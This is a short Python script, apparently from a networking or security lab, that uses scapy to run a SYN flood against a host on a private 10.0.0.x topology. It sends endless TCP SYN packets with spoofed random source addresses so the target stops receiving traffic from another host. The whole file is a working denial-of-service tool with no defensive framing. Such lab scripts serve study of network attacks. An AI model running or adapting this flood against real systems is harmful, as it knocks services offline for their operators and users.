from scapy.all import IP, TCP, send
import random

# Save all MACs from the topology
# This is assuming the attacker knows the MAC addresses of the targets
h1_MAC = "96:b7:ff:09:ad:8b"
h2_MAC = "1e:6e:91:bd:29:c6"
attacker_MAC = "e2:cd:d7:26:d9:10"

# All IPs on the topology:
h1_IP = "10.0.0.2"
h2_IP = "10.0.0.3"
attacker_IP = "10.0.0.1"

"""
Function that generates a random IP, from which we send a SYN from.
"""
def random_ip():
	# generate a random IP
	rand_IP = ""
	for i in range(3):
		rand_IP += (str(random.randint(1,254))) + "."
		
	# do the final octet separately, to avoid adding an extra period
	rand_IP += (str(random.randint(1,254)))
	# return the random IP:
	return rand_IP
	
	
#for i in range(4):
	#print(random_ip())
	
# start generating SYN packets from randomized IPs, to send to h2, so they cannot receive messages from
# h1:
print("Starting SYN flood, do CTRL+C to stop.")
while True:
	packet = IP(src=random_ip(), dst=h2_IP) / TCP(sport=random.randint(1024, 65535), dport=9999, flags="S") # flags="S" means SYN packet
	send(packet, verbose=False)

